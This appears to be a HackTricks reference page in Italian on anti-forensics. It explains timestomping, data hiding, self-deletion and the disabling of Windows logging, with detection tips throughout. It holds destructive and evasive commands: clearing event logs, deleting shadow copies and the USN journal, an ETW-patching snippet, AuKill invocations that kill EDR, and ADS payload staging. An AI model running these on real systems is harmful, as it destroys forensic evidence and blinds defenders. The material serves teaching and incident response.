# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>Tecniche anti-forensi

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>Timestamp

Un aggressore potrebbe voler **modificare i timestamp dei file** per evitare di essere rilevato.\
È possibile trovare i timestamp nella MFT negli attributi `$STANDARD_INFORMATION` \_\_ e \_\_ `$FILE_NAME`.

Entrambi gli attributi hanno 4 timestamp: **modifica**, **accesso**, **creazione** e **modifica del registro MFT** (MACE o MACB).

**Esplora risorse di Windows** e altri strumenti mostrano le informazioni di **`$STANDARD_INFORMATION`**.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp - Strumento anti-forense

Questo strumento **modifica** le informazioni sui timestamp all'interno di **`$STANDARD_INFORMATION`** **ma** **non** le informazioni all'interno di **`$FILE_NAME`**. Pertanto, è possibile **identificare** **attività** **sospette**.

### Usnjrnl

Il **registro USN** (Update Sequence Number Journal) è una funzionalità di NTFS (il file system Windows NT) che tiene traccia delle modifiche al volume. Lo strumento [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) consente di esaminare queste modifiche.

![TimeStomp - Strumento anti-forense - Usnjrnl: il registro USN (Update Sequence Number Journal) è una funzionalità di NTFS (il file system Windows NT) che tiene traccia delle modifiche al volume. Il...](<../../images/image (801).png>)

L'immagine precedente mostra l'**output** restituito dallo **strumento** , da cui si può osservare che sono state apportate alcune **modifiche** al file.

### $LogFile

**Tutte le modifiche ai metadati di un file system vengono registrate** in un processo noto come [registrazione write-ahead](https://en.wikipedia.org/wiki/Write-ahead_logging). I metadati registrati sono conservati in un file denominato `**$LogFile**`, situato nella directory radice di un file system NTFS. Strumenti come [LogFileParser](https://github.com/jschicht/LogFileParser) possono essere utilizzati per analizzare questo file e identificare le modifiche.

![Usnjrnl - $LogFile: tutte le modifiche ai metadati di un file system vengono registrate in un processo noto come registrazione write-ahead. I metadati registrati sono conservati in un file denominato $LogFile, situato nella directory radice...](<../../images/image (137).png>)

Anche in questo caso, nell'output dello strumento è possibile vedere che **sono state apportate alcune modifiche**.

Con lo stesso strumento è possibile identificare **a che ora sono stati modificati i timestamp**:

![Usnjrnl - $LogFile: con lo stesso strumento è possibile identificare a che ora sono stati modificati i timestamp](<../../images/image (1089).png>)

- CTIME: ora di creazione del file
- ATIME: ora di modifica del file
- MTIME: modifica del record MFT del file
- RTIME: ora di accesso al file

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>confronto tra `$STANDARD_INFORMATION` e `$FILE_NAME`

Un altro modo per identificare i file modificati sospetti consiste nel confrontare l'ora riportata da entrambi gli attributi, cercando **discrepanze**.

### <span class="translation-source-anchor" id="nanoseconds"></span>Nanosecondi

I timestamp **NTFS** hanno una **precisione** di **100 nanosecondi**. Pertanto, trovare file con timestamp come 2010-10-10 10:10:**00.000:0000 è molto sospetto**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace - Strumento anti-forense

Questo strumento può modificare entrambi gli attributi `$STARNDAR_INFORMATION` e `$FILE_NAME`. Tuttavia, da Windows Vista in poi, per modificare queste informazioni è necessario che il sistema operativo sia in esecuzione.

## <span class="translation-source-anchor" id="data-hiding"></span>Nascondere i dati

NTFS usa cluster e una dimensione minima delle informazioni. Ciò significa che se un file occupa un cluster e mezzo, **la metà rimanente non verrà mai utilizzata** finché il file non viene eliminato. È quindi possibile **nascondere dati in questo spazio residuo**.

Esistono strumenti come slacker che consentono di nascondere dati in questo spazio «nascosto». Tuttavia, un'analisi di `$logfile` e `$usnjrnl` può rivelare che sono stati aggiunti dei dati:

![SetMace - Strumento anti-forense - Nascondere i dati: esistono strumenti come slacker che consentono di nascondere dati in questo spazio «nascosto». Tuttavia, un'analisi di $logfile e $usnjrnl può rivelare che...](<../../images/image (1060).png>)

È quindi possibile recuperare lo spazio residuo con strumenti come FTK Imager. Si noti che questo tipo di strumenti può salvare il contenuto offuscato o persino cifrato.

## UsbKill

Si tratta di uno strumento che **spegne il computer se rileva una modifica alle** porte USB.\
Un modo per individuarlo consiste nell'esaminare i processi in esecuzione e **controllare ogni script Python in esecuzione**.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>Distribuzioni Linux live

Queste distribuzioni vengono **eseguite nella memoria** RAM. L'unico modo per rilevarle è **se il file system NTFS è montato con autorizzazioni di scrittura**. Se è montato solo con autorizzazioni di lettura, non sarà possibile rilevare l'intrusione.

## <span class="translation-source-anchor" id="secure-deletion"></span>Eliminazione sicura

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Autoeliminazione ritardata in Windows

Un'immagine di Windows in esecuzione può essere bloccata mentre il relativo processo è attivo. Un processo può delegare l'eliminazione a un processo figlio `cmd.exe`, usare `choice` come timer e terminare prima che la shell esegua `del`. Il ritardo consente al processo originale di rilasciare il proprio handle sull'immagine; se il percorso completo contiene spazi, è necessario racchiuderlo tra virgolette.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

Quando questa stringa viene fornita direttamente come argomento a `cmd.exe`, anziché essere digitata in un altro prompt interattivo di `cmd`, usare `&` invece di `^&` e `>nul` invece di `^>nul`. Questo rimuove la voce della directory; **non è una cancellazione sicura** e non elimina le tracce forensi dell'esecuzione, delle attività pianificate, del journal del file system o di altro tipo. Cerca processi `cmd.exe` di breve durata i cui argomenti della riga di comando combinano `choice /T`, `Del` e il percorso dell'immagine del processo padre.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Configurazione di Windows

È possibile disabilitare diversi metodi di registrazione di Windows per rendere molto più difficile l'indagine forense.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>Disabilitare i timestamp: UserAssist

Si tratta di una chiave del Registro di sistema che mantiene le date e gli orari di esecuzione di ciascun file eseguibile da parte dell'utente.

Per disabilitare UserAssist sono necessari due passaggi:

1. Imposta su zero entrambe le chiavi del Registro di sistema, `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` e `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled`, per indicare che vogliamo disabilitare UserAssist.
2. Cancella le sottochiavi del Registro di sistema simili a `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>`.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>Disabilitare i timestamp: Prefetch

Questa funzione salva informazioni sulle applicazioni eseguite con l'obiettivo di migliorare le prestazioni del sistema Windows. Tuttavia, può essere utile anche nelle analisi forensi.

- Esegui `regedit`
- Seleziona il percorso del file `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`
- Fai clic con il pulsante destro del mouse sia su `EnablePrefetcher` sia su `EnableSuperfetch`
- Seleziona Modifica su ciascuna voce per cambiare il valore da 1 (o 3) a 0
- Riavvia

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>Disabilitare i timestamp: ora dell'ultimo accesso

Quando si apre una cartella da un volume NTFS su un server Windows NT, il sistema impiega del tempo per **aggiornare un campo timestamp in ogni cartella elencata**, chiamato ora dell'ultimo accesso. In un volume NTFS molto utilizzato, ciò può influire sulle prestazioni.

1. Apri l'Editor del Registro di sistema (Regedit.exe).
2. Vai a `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`.
3. Cerca `NtfsDisableLastAccessUpdate`. Se non esiste, aggiungi questo valore DWORD e impostalo su 1 per disabilitare il processo.
4. Chiudi l'Editor del Registro di sistema e riavvia il server.

### <span class="translation-source-anchor" id="delete-usb-history"></span>Eliminare la cronologia USB

Tutte le **voci dei dispositivi USB** sono memorizzate nel Registro di sistema di Windows, nella chiave **USBSTOR** , che contiene sottochiavi create ogni volta che colleghi un dispositivo USB al PC o al portatile. Puoi trovare questa chiave qui: H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`. **Se la elimini** , cancellerai la cronologia USB.\
Puoi anche usare lo strumento [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) per assicurarti di averli eliminati (e per eliminarli).

Un altro file che salva informazioni sulle unità USB è `setupapi.dev.log`, che si trova in `C:\Windows\INF`. Anche questo dovrebbe essere eliminato.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>Disabilitare le copie shadow

**Elencale** con `vssadmin list shadowstorage`\
**Eliminale** eseguendo `vssadmin delete shadow`

Puoi anche eliminarle tramite interfaccia grafica seguendo i passaggi descritti in [https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html)

Per disabilitare le copie shadow, segui i [passaggi indicati qui](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows):

1. Apri il programma Servizi digitando «services» nella casella di ricerca testuale dopo aver fatto clic sul pulsante Start di Windows.
2. Nell'elenco, trova «Volume Shadow Copy», selezionalo e fai clic con il tasto destro per aprire Proprietà.
3. Scegli Disabilitato dal menu a discesa «Tipo di avvio», quindi conferma la modifica facendo clic su Applica e OK.

È anche possibile modificare nel registro la configurazione dei file da copiare nella copia shadow `HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>Sovrascrivere i file eliminati

- Puoi usare uno **strumento di Windows**: `cipher /w:C` Questo comando indica a cipher di rimuovere tutti i dati dallo spazio disponibile e inutilizzato sul disco C.
- Puoi anche usare strumenti come [**Eraser**](https://eraser.heidi.ie)

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Eliminare i registri eventi di Windows

- Windows + R --> eventvwr.msc --> Espandi «Registri di Windows» --> Fai clic con il tasto destro su ogni categoria e seleziona «Cancella registro»
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Disabilitare i registri eventi di Windows

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- Nella sezione Servizi, disabilita il servizio «Windows Event Log»
- `WEvtUtil.exec clear-log` oppure `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>Disabilitare $UsnJrnl

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>Manomissione avanzata della registrazione e delle tracce (2023-2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>Registrazione di ScriptBlock e moduli di PowerShell

Le versioni recenti di Windows 10/11 e Windows Server conservano **numerosi artefatti forensi di PowerShell** in
`Microsoft-Windows-PowerShell/Operational` (eventi 4104/4105/4106).  
Gli aggressori possono disabilitarli o cancellarli al volo:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

I difensori dovrebbero monitorare le modifiche a queste chiavi del registro e la rimozione in massa degli eventi di PowerShell.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>Patch di ETW (Event Tracing for Windows)

I prodotti di sicurezza degli endpoint si affidano molto a ETW. Un metodo di elusione diffuso nel 2024 consiste nel
modificare in memoria `ntdll!EtwEventWrite`/`EtwEventWriteFull`, così che ogni chiamata ETW restituisca `STATUS_SUCCESS`
senza generare l’evento:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

Le PoC pubbliche (ad es. `EtwTiSwallow`) implementano la stessa primitiva in PowerShell o C++.  
Poiché la patch è **locale al processo**, gli EDR in esecuzione in altri processi potrebbero non rilevarla.<sup>[[5]](#references)</sup>
Rilevamento: confrontare `ntdll` in memoria con la versione su disco oppure agganciare gli eventi prima che raggiungano la modalità utente.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>Ritorno degli Alternate Data Stream (ADS)

Nel 2023 sono state osservate campagne malware (ad es. i loader di **FIN12** ) che preparavano i binari della seconda fase
all’interno di ADS per nasconderli agli scanner tradizionali:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

Enumerare gli stream con `dir /R`, `Get-Item -Stream *` o `streams64.exe` di Sysinternals.
Copiare il file host su FAT/exFAT o tramite SMB rimuove lo stream nascosto e può essere utile
agli investigatori per recuperare il payload.

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD e “AuKill” (2023)

L’uso di driver vulnerabili propri (Bring-Your-Own-Vulnerable-Driver) è ormai una pratica comune per le **contromisure forensi** nelle
intrusioni ransomware.  
Lo strumento open source **AuKill** carica un driver firmato ma vulnerabile (`procexp152.sys`) per
sospendere o terminare gli EDR e i sensori forensi **prima della cifratura e della distruzione dei log**:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

Il driver viene rimosso in seguito, lasciando tracce minime.<sup>[[1]](#references)</sup>  
Mitigazioni: abilitare la blocklist Microsoft dei driver vulnerabili (HVCI/SAC)
e generare avvisi in caso di creazione di servizi kernel da percorsi scrivibili dall’utente.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Contromisure forensi su Linux: patch autonome e C2 nel cloud (2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>Applicazione autonoma di patch ai servizi compromessi per ridurre il rilevamento (Linux)
Gli avversari applicano sempre più spesso patch autonome a un servizio subito dopo averlo sfruttato, sia per impedire che venga sfruttato di nuovo sia per sopprimere i rilevamenti basati sulle vulnerabilità. L’idea consiste nel sostituire i componenti vulnerabili con le versioni più recenti e legittime dei binari/JAR upstream, in modo che gli scanner segnalino che l’host è aggiornato, mentre la persistenza e il C2 restano attivi.<sup>[[3]](#references)</sup>

Esempio: RCE tramite OpenWire in Apache ActiveMQ (CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- Dopo la compromissione, gli aggressori hanno scaricato JAR legittimi da Maven Central (repo1.maven.org), eliminato i JAR vulnerabili dall’installazione di ActiveMQ e riavviato il broker.
- In questo modo hanno risolto la RCE iniziale mantenendo altri punti d’appoggio (cron, modifiche alla configurazione SSH, impianti C2 separati).

Esempio operativo (illustrativo)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

Suggerimenti per l’analisi forense e la ricerca delle minacce
- Esaminare le directory dei servizi per individuare sostituzioni non pianificate di binari/JAR:
  - Debian/Ubuntu: `dpkg -V activemq` e confrontare gli hash e i percorsi dei file con i mirror dei repository.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - Verificare la presenza su disco di versioni dei JAR non appartenenti al gestore pacchetti oppure di collegamenti simbolici aggiornati al di fuori delle procedure previste.
- Cronologia: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` per correlare ctime/mtime con il periodo della compromissione.
- Cronologia della shell/telemetria dei processi: cercare prove di `curl`/`wget` verso `repo1.maven.org` o altri CDN di artefatti subito dopo lo sfruttamento iniziale.
- Gestione delle modifiche: verifica chi ha applicato la «patch» e perché, non solo che sia presente una versione corretta.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>C2 tramite servizi cloud con token bearer e stager anti-analisi
Le tecniche osservate combinavano diversi canali C2 a lunga distanza e pacchetti anti-analisi:<sup>[[3]](#references)</sup>
- Loader ELF PyInstaller protetti da password per ostacolare il sandboxing e l’analisi statica (ad es. PYZ crittografato, estrazione temporanea in `/_MEI*`).
  - Indicatori: risultati di `strings` come `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS`.
  - Artefatti di runtime: estrazione in `/tmp/_MEI*` o in percorsi personalizzati specificati con `--runtime-tmpdir`.
- C2 basato su Dropbox con token OAuth Bearer codificati nel codice
  - Indicatori di rete: `api.dropboxapi.com` / `content.dropboxapi.com` con `Authorization: Bearer <token>`.
  - Cerca nei dati di proxy/NetFlow/Zeek/Suricata connessioni HTTPS in uscita verso domini Dropbox da carichi di lavoro server che normalmente non sincronizzano file.
- C2 parallelo/di riserva tramite tunneling (ad es. Cloudflare Tunnel `cloudflared`), per mantenere il controllo se un canale viene bloccato.
  - Indicatori host: processi/unità `cloudflared`, configurazione in `~/.cloudflared/*.json`, connessioni in uscita sulla porta 443 verso i nodi edge di Cloudflare.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>Persistenza e «ripristino delle modifiche di rafforzamento» per mantenere l’accesso (esempi Linux)
Gli aggressori spesso abbinano l’applicazione autonoma di patch a meccanismi di accesso persistenti:<sup>[[3]](#references)</sup>
- Cron/Anacron: modifiche al file segnaposto `0anacron` in ogni directory `/etc/cron.*/` per l’esecuzione periodica.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- Ripristino delle modifiche di rafforzamento della configurazione SSH: abilitazione degli accessi root e modifica delle shell predefinite per gli account con privilegi limitati.
  - Cerca l’abilitazione dell’accesso root:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - Cerca shell interattive sospette sugli account di sistema (ad es. `games`):
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- Artefatti beacon casuali, con nomi brevi (8 lettere alfabetiche), salvati su disco e in contatto con il C2 cloud:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

I difensori dovrebbero correlare questi artefatti con l’esposizione esterna e gli eventi di applicazione delle patch ai servizi, per individuare le attività di autoripristino antiforense usate per nascondere lo sfruttamento iniziale.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>Esecuzione statica di comandi in shell

Un wrapper di script con un interprete incorporato e implementazioni dei comandi può eseguire le operazioni shell supportate all’interno di un unico eseguibile, invece di avviare `/bin/sh` e processi separati per le utilità. HimitsuShell crea un binario statico di questo tipo, basato su musl. A differenza dei [wrapper SHc](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md), i suoi comandi integrati non devono avviare la shell host né un processo separato per un’utilità. I comandi non supportati possono essere eseguiti tramite la shell di sistema.<sup>[[9]](#references)</sup>

Ciò riduce la visibilità dei processi shell e dei processi figli `execve`.<sup>[[9]](#references)</sup> Il processo wrapper e le sue chiamate di sistema restano osservabili tramite i tracepoint del kernel, quindi l’affermazione del progetto secondo cui sarebbe invisibile persino al tracciamento del kernel non va presa alla lettera.<sup>[[9]](#references)[[11]](#references)</sup>

Per la build x86_64 documentata, mantieni il nome `launcher.sh` per l’input e copialo nel container prima della compilazione. L’output è `safeLauncher`:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

Lo script pubblico `compile.sh` cifra lo script con AES-256-CTR, cifra il valore di scadenza e le chiavi/IV intermedi con AES-256-CBC, converte i file cifrati in array C con `xxd -i` e li collega con `lib.bc` usando `-static -s`. Anche la chiave di cifratura finale e l’IV sono incorporati, quindi si tratta di una protezione contro l’estrazione statica occasionale, non di un segreto impossibile da recuperare.<sup>[[10]](#references)</sup>

I passaggi LLVM predefiniti sono `-sobf` e `-sub`. Modifica `/var/work/compile.sh` prima della build per abilitare alternative documentate, come l’appiattimento del flusso di controllo (`fla`) o il flusso di controllo fittizio (`bcf`).<sup>[[9]](#references)[[10]](#references)</sup>

Verifica la compatibilità degli script prima di fare affidamento su questo wrapper: il progetto è pensato per la sintassi della shell POSIX, avverte che gli script Bash/Zsh potrebbero non funzionare e specifica che i comandi non inclusi nel set integrato richiamano la shell di sistema.<sup>[[9]](#references)</sup>

Per un’analisi del flusso di controllo appiattito, consulta [aggirare il flusso di controllo appiattito con una slice di esecuzione ristretta](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice).

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Sophos X-Ops – AuKill: un driver vulnerabile armato per disabilitare l’EDR (marzo 2023)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – Correzione di EtwEventWrite per la furtività: rilevamento e ricerca delle minacce (giugno 2024)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – Applicare patch per la persistenza: come il malware Linux DripDropper si diffonde nel cloud](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – RCE tramite OpenWire di Apache ActiveMQ (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [Nascondere .NET – ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – Alla scoperta di una variante di SectopRAT incorporata in software legittimo](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – comando choice](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – comando del](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [README di HimitsuShell](https://github.com/HimitsuShell/HimitsuShell)
- [10] [Script di build di HimitsuShell](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Istanze di eventi del kernel Linux e tracciamento delle chiamate di sistema](https://docs.kernel.org/trace/histogram.html)
